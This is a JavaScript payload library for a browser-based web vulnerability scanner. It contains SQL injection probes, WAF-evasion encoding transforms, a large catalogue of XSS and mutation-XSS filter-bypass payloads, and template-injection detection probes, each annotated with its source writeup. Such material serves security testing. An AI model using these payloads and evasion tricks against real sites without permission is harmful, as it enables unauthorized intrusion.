/* Aegis Lens payload library — ported from the aegis Python scanner,
   plus UNION-based SQLi and SSTI probes. Loaded into the service worker
   via importScripts. */
"use strict";

/* ------------------------------------------------------------------ */
/* SQLi                                                                */
/* ------------------------------------------------------------------ */

const ERROR_PROBES = [
  "'", '"', "')", '")', "'))",
  "' OR '1'='1", '" OR "1"="1', "' OR 1=1-- -",
  // community 2026-09: auth-bypass tautology w/ row cap (HackerDNA lab writeup)
  "' OR 1=1 limit 1-- ",
  // community 2026-10-05: lone backslash — escapes the app's own closing
  // quote on backslash-escaping sanitizers (Roundcube CVE-2026-48842 writeup,
  // Sep 2026), reopening the string → DBMS syntax error.
  "\\",
  // community 2026-10-12: double-URL-encoded quote (WAF decoding-depth
  // fingerprinting notes, Oct 2026) — if a decoder runs twice before the
  // sink, %2527 becomes ' and reopens the string → syntax error signature.
  "%2527",
  // community 2026-12-21: gb18030 lead-byte quote (PHP CVE-2026-151070
  // writeup, Dec 17 2026) — 0x81 lead byte can swallow the escaping
  // backslash in multibyte-charset sanitizers, leaving ' live → syntax error.
  "%81%27",
];

const BOOLEAN_PAIRS = [
  ["' AND '1'='1", "' AND '1'='2"],
  ["' AND 1=1-- -", "' AND 1=2-- -"],
  ['" AND "1"="1', '" AND "1"="2'],
  ["' AND 1=1#", "' AND 1=2#"],
  // community 2026-09-28: strcmp() synonym-function blind oracle (OWASP
  // WAF-bypass notes) — catches filters that signature-block ascii()/mid().
  // DB-agnostic: only MySQL evaluates strcmp, others behave identically.
  ["' AND strcmp(left('aegis',1),'a')=0-- -", "' AND strcmp(left('aegis',1),'a')=1-- -"],
  // community 2026-10-12: scientific-notation blind oracle (@ptswarm /
  // GoSecure MySQL research, sqlmap 2026 tamper set) — 1e0=1 is TRUE,
  // 1e1=1 is FALSE; slips past WAFs that only signature-block digit
  // tautologies like 1=1.
  ["' AND 1e0=1-- -", "' AND 1e1=1-- -"],
  // community 2026-11-23: column-existence blind oracle (mll.sh,
  // "bypassing WAF rate limiting to prove blind sqli", Apr 2026) — a real
  // column name keeps the query valid (baseline page), a nonsense column
  // errors out. Slips past WAFs that signature-block 1=1 tautologies.
  ["' AND id='1", "' AND aegis_nosuchcol='1"],
  // community 2026-12-28: SQL hex-literal blind oracle (UBIKA WAAP Gateway
  // CVE-2026-149359, Dec 18 2026) — the WAF decoding engine did not decode
  // SQL hexadecimal literal notation, so 0x61 ('a') reached the app unseen
  // by signatures. MySQL evaluates 0x61=0x61 TRUE, 0x61=0x62 FALSE; no
  // quoted tautology for a signature filter to match.
  ["' AND 0x61=0x61-- -", "' AND 0x61=0x62-- -"],
];

// canary-based UNION confirmation: {cols, build(canary)}
const UNION_PROBES = [
  { cols: 1, build: (c) => `' UNION SELECT '${c}'-- -` },
  { cols: 2, build: (c) => `' UNION SELECT '${c}','${c}2'-- -` },
];

// probes that get the evasion treatment on pass 2
const EVADE_BASE = ["'", '"', "')"];

const ERROR_SIGS = [
  [/you have an error in your sql syntax/i, "MySQL"],
  [/warning:\s*mysql/i, "MySQL"],
  [/mysqli?_[a-z_]+\(\)/i, "MySQL"],
  [/valid mysql result/i, "MySQL"],
  [/mysql server version/i, "MySQL"],
  [/mariadb server version/i, "MariaDB"],
  [/pg_query\(\)|pg_exec\(\)/i, "PostgreSQL"],
  [/unterminated quoted string/i, "PostgreSQL"],
  [/postgresql.+error/i, "PostgreSQL"],
  [/warning.+pg_/i, "PostgreSQL"],
  [/unclosed quotation mark/i, "MSSQL"],
  [/microsoft ole db provider for sql server/i, "MSSQL"],
  [/odbc sql server driver/i, "MSSQL"],
  [/ora-01756|ora-00933|quoted string not properly terminated/i, "Oracle"],
  [/oracle error/i, "Oracle"],
  [/sqlite3?::|sqlite error/i, "SQLite"],
  [/near .+ syntax error/i, "SQLite"],
  [/xpathexception|invalid xpath/i, "XPath"],
  [/ldapexception|supplied argument is not a valid ldap/i, "LDAP"],
  [/sql syntax/i, "Generic"],
  [/database error/i, "Generic"],
  [/db error/i, "Generic"],
  [/syntax error.+query/i, "Generic"],
];

/* ---------------- WAF-evasion transforms (ported from aegis) -------- */

const TRANSFORMS = {
  randomcase: (p) => [...p].map((c) => (Math.random() < 0.5 ? c.toUpperCase() : c.toLowerCase())).join(""),
  space2comment: (p) => p.replace(/ /g, "/**/"),
  tabspace: (p) => p.replace(/ /g, "\t"),
  newlinespace: (p) => p.replace(/ /g, "\n"),
  charencode: (p) =>
    [...p].map((c) => (/[a-zA-Z0-9]/.test(c) ? c : "%" + c.charCodeAt(0).toString(16).toUpperCase().padStart(2, "0"))).join(""),
  doubleencode: (p) => TRANSFORMS.charencode(p).replace(/%/g, "%25"),
  "versioned-comments": (p) =>
    p.replace(/\b(UNION|SELECT|AND|OR|FROM|WHERE|SLEEP)\b/gi, (m) => `/*!50000${m.toUpperCase()}*/`),
  nullbyte: (p) => p + "%00",
  "keyword-split": (p) => {
    const pairs = [["UNION", "UN/**/ION"], ["SELECT", "SEL/**/ECT"], ["AND", "A/**/ND"], ["OR", "O/**/R"],
                   ["FROM", "F/**/ROM"], ["WHERE", "W/**/HERE"], ["SLEEP", "SL/**/EEP"]];
    let out = p;
    for (const [kw, split] of pairs) out = out.replace(new RegExp(`\\b${kw}\\b`, "gi"), split);
    return out;
  },
  // community 2026-09: Claroty/Noam Moshe JSON-syntax WAF blind — WAFs that
  // can't parse JSON fail open on JSON-wrapped SQLi. Cheap to test, harmless.
  jsonwrap: (p) => `{"a":"${p}"}`,
  // community 2026-09: XML hex-entity keyword encoding (PortSwigger lab
  // writeups) — hides SQL keywords from pattern-matching filters.
  xmlentities: (p) => {
    const hex = (s) => [...s].map((c) => `&#x${c.charCodeAt(0).toString(16)};`).join("");
    return p.replace(/\b(UNION|SELECT|AND|OR|FROM|WHERE|SLEEP)\b/gi, (m) => hex(m));
  },
  // community 2026-09-28: XML decimal-entity keyword encoding (PortSwigger
  // "filter bypass via XML encoding" lab writeups, Sep 2026) — filters that
  // normalize hex entities still miss the decimal form.
  "xmlentities-dec": (p) => {
    const dec = (s) => [...s].map((c) => `&#${c.charCodeAt(0)};`).join("");
    return p.replace(/\b(UNION|SELECT|AND|OR|FROM|WHERE|SLEEP)\b/gi, (m) => dec(m));
  },
  // community 2026-10-05: form-feed whitespace (WAF-bypass skill roundups,
  // Sep 2026) — \x0c is valid SQL whitespace in MySQL/PostgreSQL, but regex
  // WAFs that only allow [ \t\n] miss it.
  ffspace: (p) => p.replace(/ /g, "\x0c"),
  // community 2026-11-16: Unicode-normalization quote encoding (AppCheck
  // NFKC research; BWAFSQLi "Quotation Mark Encoding") — fullwidth
  // apostrophe U+FF07 / quotation mark U+FF02 normalize back to ' / " on
  // backends that NFKC-normalize input after filtering, reopening the
  // string → DBMS syntax error. Percent-encoded so enc() preserves it.
  uninorm: (p) => p.replace(/'/g, "%EF%BC%87").replace(/"/g, "%EF%BC%82"),
  // community 2026-11-30: Ghost Bits / Cast Attack (Black Hat Asia 2026,
  // Bai & Chen) — Java silently narrows a 16-bit char to an 8-bit byte,
  // dropping the high bits: U+0127 ('ħ') rebuilds to ', U+0122 ('Ģ') to ",
  // and U+01xx letters to their ASCII base. The WAF sees harmless Unicode
  // while a Java backend (Tomcat/Spring/Jetty/...) reconstructs the attack
  // bytes. encodeURIComponent emits the UTF-8 %XX form, which enc()
  // preserves.
  ghostbits: (p) => {
    const ghost = (c) => String.fromCharCode(c.charCodeAt(0) + 0x100);
    return p.replace(/['"]/g, ghost)
            .replace(/\b(UNION|SELECT|AND|OR|FROM|WHERE|SLEEP)\b/gi, (m) => [...m].map(ghost).join(""));
  },
};

const LEVEL_TRANSFORMS = {
  1: [],
  2: ["randomcase", "space2comment", "tabspace", "charencode"],
  3: ["randomcase", "space2comment", "tabspace", "newlinespace", "charencode",
      "doubleencode", "versioned-comments", "nullbyte", "keyword-split",
      "jsonwrap", "xmlentities", "xmlentities-dec", "ffspace", "uninorm",
      "ghostbits"],
};

/* encodeURIComponent that preserves intentional %XX sequences from transforms */
function enc(v) {
  return encodeURIComponent(v).replace(/%25([0-9A-Fa-f]{2})/g, "%$1");
}

/* ------------------------------------------------------------------ */
/* XSS — full 22-probe catalogue from aegis                             */
/* ------------------------------------------------------------------ */

// {name, template ({C} = canary), kinds: subset of tag/js}
const XSS_PROBES = [
  { name: "html-script", t: "<script>{C}</script>", kinds: ["tag"] },
  { name: "html-svg", t: "<svg onload={C}>", kinds: ["tag"] },
  { name: "html-svg-quoted", t: '<svg onload="{C}">', kinds: ["tag"] },
  { name: "html-img", t: "<img src=x onerror={C}>", kinds: ["tag"] },
  { name: "html-details", t: "<details open ontoggle={C}>", kinds: ["tag"] },
  { name: "html-body", t: "<body onload={C}>", kinds: ["tag"] },
  { name: "html-iframe", t: '<iframe srcdoc="<svg onload={C}>">', kinds: ["tag"] },
  { name: "html-video", t: "<video><source onerror={C}>", kinds: ["tag"] },
  { name: "attr-dquote", t: '"><svg onload={C}>', kinds: ["tag"] },
  { name: "attr-squote", t: "'><svg onload={C}>", kinds: ["tag"] },
  { name: "attr-nospace", t: '"><svg/onload={C}>', kinds: ["tag"] },
  { name: "js-squote", t: "';{C};//", kinds: ["js"] },
  { name: "js-dquote", t: '";{C};//', kinds: ["js"] },
  { name: "js-template", t: "${" + "{C}" + "}", kinds: ["js"] },
  { name: "js-backtick", t: "`;{C};//", kinds: ["js"] },
  { name: "script-close", t: "</script><svg onload={C}>", kinds: ["tag", "js"] },
  { name: "evade-case", t: "<ScRiPt>{C}</ScRiPt>", kinds: ["tag"] },
  { name: "evade-nested", t: "<scr<script>ipt>{C}</scr</script>ipt>", kinds: ["tag"] },
  { name: "evade-nospace", t: "<svg/onload={C}>", kinds: ["tag"] },
  { name: "evade-tab", t: "<svg\tonload={C}>", kinds: ["tag"] },
  { name: "evade-entity", t: "&#x3c;svg onload={C}&#x3e;", kinds: ["tag"] },
  { name: "evade-comment", t: "<!--><svg onload={C}>", kinds: ["tag"] },
  // --- community additions 2026-09 (cheatsheet / writeup roundup) ---
  { name: "html-marquee", t: "<marquee onstart={C}>", kinds: ["tag"] },
  { name: "html-video-err", t: "<video src=x onerror={C}>", kinds: ["tag"] },
  { name: "html-audio", t: "<audio src=x onerror={C}>", kinds: ["tag"] },
  { name: "html-input-focus", t: "<input onfocus={C} autofocus>", kinds: ["tag"] },
  { name: "html-math-nest", t: "<math><mtext><table><mglyph><style><img src=x onerror={C}>", kinds: ["tag"] },
  // --- community additions 2026-09-28 (web-indexed writeup roundup) ---
  // SVG <animate> href hijack: bypasses filters blocking both event handlers
  // and href attributes (PortSwigger XSS lab writeup, Sep 2026).
  { name: "svg-animate-href", t: '<svg><a><animate attributeName="href" values="javascript:{C}"/><text x="20" y="20">click</text></a></svg>', kinds: ["tag"] },
  // <noscript> mutation XSS: parser keeps the <p> inert until </noscript>, so
  // the trailing <img onerror> becomes a live element (SafePaste mXSS writeup).
  { name: "mxss-noscript", t: '<noscript><p title="x</noscript><img src=x onerror={C}>', kinds: ["tag"] },
  // --- community additions 2026-10-05 (web-indexed writeup roundup) ---
  // SVG <animatetransform onbegin>: animation-event vector that fires even
  // where onload/onclick handlers are filtered (PortSwigger lab writeup).
  { name: "svg-animatetransform", t: "<svg><animatetransform onbegin={C} attributeName=transform>", kinds: ["tag"] },
  // HTML-entity quote breakout for JS-string contexts: &apos; decodes in the
  // browser after server-side backslash escaping has already run
  // (PortSwigger lab writeup).
  { name: "js-apos-entity", t: "&apos;);{C}//", kinds: ["js"] },
  // Namespaced/custom element: slips past sanitizers that only strip known
  // tags, keeping the event handler live (SunEditor CVE-2026-59167 writeup).
  { name: "namespaced-tag", t: '<a:b src="/x" onclick={C}>click</a:b>', kinds: ["tag"] },
  // --- community additions 2026-10-12 (web-indexed writeup roundup) ---
  // javascript: URI in an anchor href — survives filters that only strip
  // event handlers (PortSwigger XSS cheatsheet family).
  { name: "html-a-href", t: '<a href="javascript:{C}">click me</a>', kinds: ["tag"] },
  // javascript: URI as iframe src — no event handler needed at all.
  { name: "html-iframe-src", t: '<iframe src="javascript:{C}">', kinds: ["tag"] },
  // javascript: URI in form action — fires on submit via the Go button.
  { name: "html-form-action", t: '<form action="javascript:{C}"><input type=submit value=go>', kinds: ["tag"] },
  // --- community additions 2026-10-19 (web-indexed writeup roundup) ---
  // <details> ontoggle with atob bracket-notation payload — no quotes,
  // parens, commas, dots, or banned keywords; top aliases window and
  // atob decodes the base64'd sink (Intigriti May 2026 SCA challenge
  // writeup: <details open ontoggle=top[atob`YWxlcnQ=`]`1`>).
  { name: "html-details-atob", t: "<details open ontoggle=top[atob`{C}`]>", kinds: ["tag"] },
  // Obscure event handler (onpointermove) + comment-injection prefix —
  // filters that strip onload/onerror/onclick miss uncommon handlers
  // (Synack SAP Concur stored-XSS writeup, Aug 2026: Akamai WAF bypassed
  // with ?<!><!-><h2 onpointermove=...>).
  { name: "html-obscure-event", t: "<!--><h2 onpointermove={C}>x</h2>", kinds: ["tag"] },
  // CSS backslash-escape keyword obfuscation: sanitizers that strip
  // backslashes before the keyword check miss \69 = "i" per CSS 4.3.7
  // escapes (Wiz CVE-2026-28348 bleach writeup, Oct 2026); same family
  // as the \65xpression() IE variant.
  { name: "css-backslash-import", t: "<style>@\\69mport '{C}'</style>", kinds: ["tag"] },
  // --- community additions 2026-11-16 (web-indexed writeup roundup) ---
  // Tag-name JS reconstruction: the payload hides in the tag name and is
  // pulled back via localName into the onfocus handler, which then executes
  // it — bypasses WAFs/blocklists that only scan attribute values
  // (PortSwigger Research, "What's in a tag name? JavaScript, apparently",
  // Aug 25 2026). Canary sits in the tag-name slot.
  { name: "tagname-localname", t: '<{C} onfocus="attributes[0].value=localName,new onfocus" autofocus tabindex=1>', kinds: ["tag"] },
  // oncontentvisibilityautostatechange: fires with no user interaction when
  // content-visibility is auto (PortSwigger XSS cheat sheet, "event handlers
  // that do not require user interaction" section).
  { name: "html-contentvisibility", t: "<xss oncontentvisibilityautostatechange={C} style=display:block;content-visibility:auto>", kinds: ["tag"] },
  // --- community additions 2026-11-23 (web-indexed writeup roundup) ---
  // "Context-switching machine gun" mXSS: 17-element parser-state chain
  // (table foster-parenting -> MathML integration point -> nested table ->
  // SVG foreignObject -> formatting-element stack) that re-parents the
  // trailing <script> out of sanitized containment (frankhacks, Sep 2026).
  // Distinct chain + script sink vs the existing html-math-nest probe.
  { name: "mxss-machinegun", t: '<table><tr><td><math><mtext><table><mglyph><style><svg><foreignObject><div xmlns="http://www.w3.org/1999/xhtml"><p><b><p><button><p><script>{C}</script>', kinds: ["tag"] },
  // <video onloadstart>: media load-start event fires with no user
  // interaction when the fetch begins, even for a bad src (2026 XSS
  // cheatsheet roundup, srl.exp.net "2025-2026 payload additions").
  { name: "html-video-onloadstart", t: "<video onloadstart={C} src=x></video>", kinds: ["tag"] },
  // ES6 module import: executes JS without a classic <script src> — the
  // data: URL carries the canary (2026 XSS cheatsheet roundup).
  { name: "html-script-module", t: `<script type="module">import('data:text/javascript,{C}')</script>`, kinds: ["tag"] },
  // Minus-operator JS-string breakout: '-{C}-' escapes a single-quoted JS
  // string with no semicolon, plus, or angle brackets — bypasses filters
  // that block ; + % " < > (Root-Me DOM-XSS writeup, Nov 18 2026).
  { name: "js-minus", t: "'-{C}-'", kinds: ["js"] },
  // --- community additions 2026-11-30 (web-indexed writeup roundup) ---
  // Tag-name XSS, second sink: javascript: URI navigation — the canary
  // rides in the tag name after JAVASCRIPT:, localName hands it back
  // lowercased, and location= navigates to it (PortSwigger Research,
  // "What's in a tag name? JavaScript, apparently", Aug 25 2026; distinct
  // sink from the tagname-localname constructor-eval probe).
  { name: "tagname-location", t: "<JAVASCRIPT:{C} onfocus=location=localName autofocus tabindex=1>", kinds: ["tag"] },
  // Tag-name XSS, forgotten retrieval primitive: getAttributeNode('onfocus')
  // instead of attributes[0] (same PortSwigger research writeup).
  { name: "tagname-getattrnode", t: `<{C} onfocus="getAttributeNode('onfocus').value=localName,onfocus()" autofocus tabindex=1>`, kinds: ["tag"] },
  // Tag-name XSS, eval sink via the part attribute: the part attribute
  // turns the handler string into an array, Function/eval executes the
  // localName portion (same PortSwigger research writeup).
  { name: "tagname-part-eval", t: `<{C} onfocus="event=localName;part=onfocus,onfocus=Function,eval(part[1])()" tabindex=1 autofocus>`, kinds: ["tag"] },
  // --- community additions 2026-12-14 (web-indexed writeup roundup) ---
  // Marker processing-instruction mXSS: <template for> streams its contents
  // to the <?marker?> inside MathML, where <style> is not raw text, so the
  // img the sanitizer saw as inert style text becomes a live tag
  // (PortSwigger Research, "HyperText Mischief Language", Dec 2 2026).
  { name: "mxss-marker-template", t: '<div><math><?marker name="x"?></math></div><template for="x"><style><img src=x onerror={C}></style></template>', kinds: ["tag"] },
  // AntiSamy conditional-comment close: stripping [if IE] glues the dashes
  // into ---!>, which browsers treat as a comment close (--!>) even though
  // the serializer only checked for -->, freeing the img (same research).
  { name: "mxss-conditional-comment", t: "<div><!-- --[if IE]-!><img src=x onerror={C}> --></div>", kinds: ["tag"] },
  // Dangling-textarea breakout: a sanitizer that serializes an empty
  // textarea as <textarea/> leaves the browser inside a textarea, so the
  // </textarea> hidden in this title attribute ends it and the trailing
  // img becomes live (same research).
  { name: "mxss-textarea-title", t: '<img title="</textarea><img src=x onerror={C}>">', kinds: ["tag"] },
  // --- community additions 2026-12-28 (web-indexed writeup roundup) ---
  // Tagged-template javascript: URI: prompt`...` calls prompt with no
  // parentheses, so WAFs signature-matching alert(/prompt( miss it
  // (Synack "DOM XSS Filter Bypass: Three Filters, One Payload",
  // Nov 10 2026: javascript:prompt`...${origin}`).
  { name: "js-uri-template-tag", t: '<a href="javascript:prompt`{C}`">click</a>', kinds: ["tag"] },
  // Parenthesis-free event-prototype toString swap: onload rewires
  // Event.prototype.toString to itself and returns the canary, so when
  // pageshow fires alert(event) the browser stringifies via onload and
  // shows the canary — no call parentheses anywhere (PortSwigger
  // Research, "XSS golfing with AI", Dec 22 2026).
  { name: "svg-onpageshow-tostring", t: "<svg/onload=Event.prototype.toString=onload;onpageshow=alert;return'{C}'>", kinds: ["tag"] },
];

const XSS_LEVEL_CUTOFF = { 1: 16, 2: 20, 3: 52 };

/* ------------------------------------------------------------------ */
/* SSTI — distinctive-math probes (detection only)                     */
/* ------------------------------------------------------------------ */

const SSTI_FACTOR_A = 1337, SSTI_FACTOR_B = 7331;
const SSTI_EXPECTED = String(SSTI_FACTOR_A * SSTI_FACTOR_B); // 9801547
const SSTI_EXPECTED_ALT = "7777777"; // {{7*'7'}} — Jinja2 string repeat (not Twig)
const SSTI_PROBES = [
  `{{${SSTI_FACTOR_A}*${SSTI_FACTOR_B}}}`,
  `\${${SSTI_FACTOR_A}*${SSTI_FACTOR_B}}`,
  // community 2026-09: more engine fingerprints
  `<%=${SSTI_FACTOR_A}*${SSTI_FACTOR_B}%>`, // ERB / EJS
  `#{${SSTI_FACTOR_A}*${SSTI_FACTOR_B}}`,   // Mako / Pebble
  `*{${SSTI_FACTOR_A}*${SSTI_FACTOR_B}}`,   // Thymeleaf
  `{{7*'7'}}`,                              // Jinja2-vs-Twig distinguisher
  // community 2026-09-28: {% %} tag evaluation (Django-family, Pongo2/Go
  // templates per Nullcon 2026 research) — reuses SSTI_EXPECTED, so no
  // background.js change is needed.
  `{% if ${SSTI_FACTOR_A}*${SSTI_FACTOR_B}==${SSTI_EXPECTED} %}${SSTI_EXPECTED}{% endif %}`,
  // community 2026-10-05: two more engines — both yield SSTI_EXPECTED,
  // so no background.js change is needed.
  `#set($aegis=${SSTI_FACTOR_A}*${SSTI_FACTOR_B})$aegis`, // Apache Velocity
  `{if ${SSTI_FACTOR_A}*${SSTI_FACTOR_B}==${SSTI_EXPECTED}}${SSTI_EXPECTED}{/if}`, // Smarty3
  // community 2026-10-12: three more engine fingerprints (bug-bounty SSTI
  // skill roundups, Oct 2026) — all evaluate to SSTI_EXPECTED (9801547),
  // so no background.js change is needed.
  `[=${SSTI_FACTOR_A}*${SSTI_FACTOR_B}]`, // FreeMarker alt delimiter (2.3.4+)
  `@(${SSTI_FACTOR_A}*${SSTI_FACTOR_B})`, // Razor explicit expression
  `[[${"$"}{${SSTI_FACTOR_A}*${SSTI_FACTOR_B}}]]`, // Thymeleaf inline
];

/* ------------------------------------------------------------------ */
/* Scan planning (progress bar)                                         */
/* ------------------------------------------------------------------ */

function planCounts(nParams, opts, level) {
  const lv = Math.min(Math.max(level || 1, 1), 3);
  let per = 1; // baseline
  if (opts.sqli) {
    per += ERROR_PROBES.length + BOOLEAN_PAIRS.length * 2 + UNION_PROBES.length;
    if (lv >= 2) per += EVADE_BASE.length * LEVEL_TRANSFORMS[lv].length;
  }
  if (opts.xss) per += XSS_PROBES.slice(0, XSS_LEVEL_CUTOFF[lv]).length;
  if (opts.ssti) per += SSTI_PROBES.length;
  let total = nParams * per;
  if (opts.headers || opts.cve) total += 1; // shared page fetch
  if (opts.cve) total += 5; // exposed-path probes
  return total;
}
